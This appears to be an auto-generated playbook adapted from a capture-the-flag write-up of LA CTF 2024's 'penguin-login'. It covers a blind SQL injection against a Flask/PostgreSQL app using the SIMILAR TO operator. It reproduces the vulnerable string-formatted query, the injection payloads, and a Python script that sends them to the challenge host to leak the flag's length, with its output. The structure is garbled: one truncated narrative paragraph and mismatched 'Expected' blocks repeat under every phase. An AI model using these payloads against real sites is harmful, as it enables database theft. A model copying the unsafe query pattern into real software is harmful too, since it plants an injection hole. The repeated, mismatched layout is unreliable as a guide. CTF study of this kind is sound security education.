# penguin-login

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-EE923D6B9DBCDD88`
> Repository: siunam321/CTF-Writeups
> Original path: LA-CTF-2024/web/penguin-login/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/LA-CTF-2024/web/penguin-login/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** LA CTF 2024
**Difficulty:** 

## Description

Solved by: @siunam, @colonneil 182 solves / 392 points Author: r2uwu2 Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆

## Concept

Solved by: @siunam, @colonneil 182 solves / 392 points Author: r2uwu2 Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for penguin-login and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Enumeration (command 3)
- Exploitation

## Tools

burpsuite, python, file, docker

## Phases

### enumeration: Enumeration

Index page: In here, it has an input box. Let's enter some dummy text into it: Burp Suite HTTP history: When we submit the form, it'll send a POST request to /submit with parameter name username. Not much we can do in here, let's read through this web application's source code! In this challenge, we can download a file: After reading the source code, we have the following findings: The DBMS (Database Management System) is PostgreSQL: The database is initialized when the Flask app is running: In

```bash
┌[siunam♥Mercury]-(~/ctf/LA-CTF-2024/web/penguin-login)-[2024.02.19|15:49:08(HKT)]
└> file penguin-login.zip
penguin-login.zip: Zip archive data, at least v2.0 to extract, compression method=deflate
┌[siunam♥Mercury]-(~/ctf/LA-CTF-2024/web/penguin-login)-[2024.02.19|15:49:09(HKT)]
└> unzip penguin-login.zip
Archive:  penguin-login.zip
  inflating: app.py
  inflating: docker-compose.yaml
  inflating: Dockerfile
 extracting: requirements.txt
```

**Expected:** [...]
import os
from functools import cache
[...]
import psycopg2
[...]
@cache
def get_database_connection():
    # Get database credentials from environment variables
    db_user = os.environ.get("POSTGRES_USER")
    db_password = os.environ.get("POSTGRES_PASSWORD")
    db_host = "db"

    # Establish a connection to the PostgreSQL database
    connection = psycopg2.connect(user=db_user, password=<REDACTED_SECRET>, host=db_host)

    return connection
[...]
...
[...]
from flask import Flask, request

app = Flask(__name__)
flag = Path("/app/flag.txt").read_text().strip()
[...]
with app.app_context():
    conn = get_database_connection()
    create_sql = """
        DROP TABLE IF EXISTS penguins;
        CREATE TABLE IF NOT EXISTS penguins (
            name TEXT
        )
    """
    with conn.cursor() as curr:
        curr.execute(create_sql)
        curr.execute("SELECT COUNT(*) FROM penguins")
        if curr.fetchall()[0][0] == 0:
            curr.execute("INSERT INTO penguins (name) VALUES ('peng')")
            curr.execute("INSERT INTO penguins (name) VALUES ('emperor')")
            curr.execute("INSERT INTO penguins (name) VALUES ('%s')" % (flag))
        conn.commit()
[..

### enumeration: Enumeration (command 2)

Index page: In here, it has an input box. Let's enter some dummy text into it: Burp Suite HTTP history: When we submit the form, it'll send a POST request to /submit with parameter name username. Not much we can do in here, let's read through this web application's source code! In this challenge, we can download a file: After reading the source code, we have the following findings: The DBMS (Database Management System) is PostgreSQL: The database is initialized when the Flask app is running: In

```python
with conn.cursor() as curr:
    curr.execute("SELECT * FROM penguins WHERE name = '%s'" % username)
    result = curr.fetchall()
```

**Expected:** [...]
import os
from functools import cache
[...]
import psycopg2
[...]
@cache
def get_database_connection():
    # Get database credentials from environment variables
    db_user = os.environ.get("POSTGRES_USER")
    db_password = os.environ.get("POSTGRES_PASSWORD")
    db_host = "db"

    # Establish a connection to the PostgreSQL database
    connection = psycopg2.connect(user=db_user, password=<REDACTED_SECRET>, host=db_host)

    return connection
[...]
...
[...]
from flask import Flask, request

app = Flask(__name__)
flag = Path("/app/flag.txt").read_text().strip()
[...]
with app.app_context():
    conn = get_database_connection()
    create_sql = """
        DROP TABLE IF EXISTS penguins;
        CREATE TABLE IF NOT EXISTS penguins (
            name TEXT
        )
    """
    with conn.cursor() as curr:
        curr.execute(create_sql)
        curr.execute("SELECT COUNT(*) FROM penguins")
        if curr.fetchall()[0][0] == 0:
            curr.execute("INSERT INTO penguins (name) VALUES ('peng')")
            curr.execute("INSERT INTO penguins (name) VALUES ('emperor')")
            curr.execute("INSERT INTO penguins (name) VALUES ('%s')" % (flag))
        conn.commit()
[..

### enumeration: Enumeration (command 3)

Index page: In here, it has an input box. Let's enter some dummy text into it: Burp Suite HTTP history: When we submit the form, it'll send a POST request to /submit with parameter name username. Not much we can do in here, let's read through this web application's source code! In this challenge, we can download a file: After reading the source code, we have the following findings: The DBMS (Database Management System) is PostgreSQL: The database is initialized when the Flask app is running: In

```python
if len(result):
    return "We found a penguin!!!!!", 200
return "No penguins sadg", 201
```

**Expected:** [...]
import os
from functools import cache
[...]
import psycopg2
[...]
@cache
def get_database_connection():
    # Get database credentials from environment variables
    db_user = os.environ.get("POSTGRES_USER")
    db_password = os.environ.get("POSTGRES_PASSWORD")
    db_host = "db"

    # Establish a connection to the PostgreSQL database
    connection = psycopg2.connect(user=db_user, password=<REDACTED_SECRET>, host=db_host)

    return connection
[...]
...
[...]
from flask import Flask, request

app = Flask(__name__)
flag = Path("/app/flag.txt").read_text().strip()
[...]
with app.app_context():
    conn = get_database_connection()
    create_sql = """
        DROP TABLE IF EXISTS penguins;
        CREATE TABLE IF NOT EXISTS penguins (
            name TEXT
        )
    """
    with conn.cursor() as curr:
        curr.execute(create_sql)
        curr.execute("SELECT COUNT(*) FROM penguins")
        if curr.fetchall()[0][0] == 0:
            curr.execute("INSERT INTO penguins (name) VALUES ('peng')")
            curr.execute("INSERT INTO penguins (name) VALUES ('emperor')")
            curr.execute("INSERT INTO penguins (name) VALUES ('%s')" % (flag))
        conn.commit()
[..

### exploitation: Exploitation

Based on the above findings, we can exfiltrate the flag via exploiting Blind-based SQL injection with SIMILAR TO operator! Now, our payload can be: But wait, this will cause syntax error because the single quote didn't get closed. We also can't use comment because those characters aren't in the allowed_chars: To bypass that, we can just leave the single quote open, like this: Uhh... Then? How can we use regular expression pattern to leak the flag? According to W3Schools, PostgreSQL has some wild

Documented artifact:
' OR name SIMILAR TO ''

**Expected:** ┌[siunam♥Mercury]-(~/ctf/LA-CTF-2024/web/penguin-login)-[2024.02.19|16:43:37(HKT)]
└> python3 exploit.py
[*] Length 4 returned boolean value True, but the length is same as the database's penguin name
[*] Length 7 returned boolean value True, but the length is same as the database's penguin name
[+] We found the correct flag string length: 45
...
┌[siunam♥Mercury]-(~/ctf/LA-CTF-2024/web/penguin-login)-[2024.02.19|21:43:59(HKT)]
└> python3 exploit.py
[*] Leaking the flag string length...
[*] Length 4 returned boolean value True, but the length is same as the database's penguin name "peng"
[*] Length 7 returned boolean value True, but the length is same as the database's penguin name "emperor"
[*] Finding flag string length | Current length: 45
[+] We found the correct flag string length: 45
[*] Leaking the flag...
[*] Brute forcing character "0" | Current leaked flag: <REDACTED_FLAG>
[+] The flag has been fully leaked! Flag: <REDACTED_FLAG>

### exploitation: Exploitation (command 2)

Based on the above findings, we can exfiltrate the flag via exploiting Blind-based SQL injection with SIMILAR TO operator! Now, our payload can be: But wait, this will cause syntax error because the single quote didn't get closed. We also can't use comment because those characters aren't in the allowed_chars: To bypass that, we can just leave the single quote open, like this: Uhh... Then? How can we use regular expression pattern to leak the flag? According to W3Schools, PostgreSQL has some wild

Documented artifact:
' OR name SIMILAR TO '

**Expected:** ┌[siunam♥Mercury]-(~/ctf/LA-CTF-2024/web/penguin-login)-[2024.02.19|16:43:37(HKT)]
└> python3 exploit.py
[*] Length 4 returned boolean value True, but the length is same as the database's penguin name
[*] Length 7 returned boolean value True, but the length is same as the database's penguin name
[+] We found the correct flag string length: 45
...
┌[siunam♥Mercury]-(~/ctf/LA-CTF-2024/web/penguin-login)-[2024.02.19|21:43:59(HKT)]
└> python3 exploit.py
[*] Leaking the flag string length...
[*] Length 4 returned boolean value True, but the length is same as the database's penguin name "peng"
[*] Length 7 returned boolean value True, but the length is same as the database's penguin name "emperor"
[*] Finding flag string length | Current length: 45
[+] We found the correct flag string length: 45
[*] Leaking the flag...
[*] Brute forcing character "0" | Current leaked flag: <REDACTED_FLAG>
[+] The flag has been fully leaked! Flag: <REDACTED_FLAG>

### exploitation: Exploitation (command 3)

Based on the above findings, we can exfiltrate the flag via exploiting Blind-based SQL injection with SIMILAR TO operator! Now, our payload can be: But wait, this will cause syntax error because the single quote didn't get closed. We also can't use comment because those characters aren't in the allowed_chars: To bypass that, we can just leave the single quote open, like this: Uhh... Then? How can we use regular expression pattern to leak the flag? According to W3Schools, PostgreSQL has some wild

```python
#!/usr/bin/env python3
import requests

class Exploit:
    def __init__(self, baseUrl):
        self.baseUrl = baseUrl
        self.SUBMIT_ROUTE = '/submit'
        self.WILDCARD_CHARACTER = '_'
        self.EXCLUDED_NAMES = ('peng', 'emperor')
        self.EXCLUDED_NAMES_LENGTH = (len(self.EXCLUDED_NAMES[0]), len(self.EXCLUDED_NAMES[1]))

    def leakFlagStringLength(self):
        for length in range(1, 100):
            print(f'[*] Finding flag string length. Current length: {length}', end='\r')

            payload = f"' OR name SIMILAR TO '{self.WILDCARD_CHARACTER * length}"
            data = {
                'username': payload
            }
            
            response = requests.post(f'{self.baseUrl}{self.SUBMIT_ROUTE}', data=data)
            isFailed = True if response.status_code == 201 else False
            if isFailed:
                continue
            if length == self.EXCLUDED_NAMES_LENGTH[0] or length == self.EXCLUDED_NAMES_LENGTH[1]:
                print(f'[*] Length {length} returned boolean value True, but the length is same as the database\'s penguin name')
                continue

            return length

if __name__ == '__main__':
    baseUrl = 'https://penguin.chall.lac.tf'
    exploit = Exploit(baseUrl)

    flagStringLength = exploit.leakFlagStringLength()
    print(f'[+] We found the correct flag string length: {flagStringLength}')
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/LA-CTF-2024/web/penguin-login)-[2024.02.19|16:43:37(HKT)]
└> python3 exploit.py
[*] Length 4 returned boolean value True, but the length is same as the database's penguin name
[*] Length 7 returned boolean value True, but the length is same as the database's penguin name
[+] We found the correct flag string length: 45
...
┌[siunam♥Mercury]-(~/ctf/LA-CTF-2024/web/penguin-login)-[2024.02.19|21:43:59(HKT)]
└> python3 exploit.py
[*] Leaking the flag string length...
[*] Length 4 returned boolean value True, but the length is same as the database's penguin name "peng"
[*] Length 7 returned boolean value True, but the length is same as the database's penguin name "emperor"
[*] Finding flag string length | Current length: 45
[+] We found the correct flag string length: 45
[*] Leaking the flag...
[*] Brute forcing character "0" | Current leaked flag: <REDACTED_FLAG>
[+] The flag has been fully leaked! Flag: <REDACTED_FLAG>

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `LA-CTF-2024/web/penguin-login/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/LA-CTF-2024/web/penguin-login/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
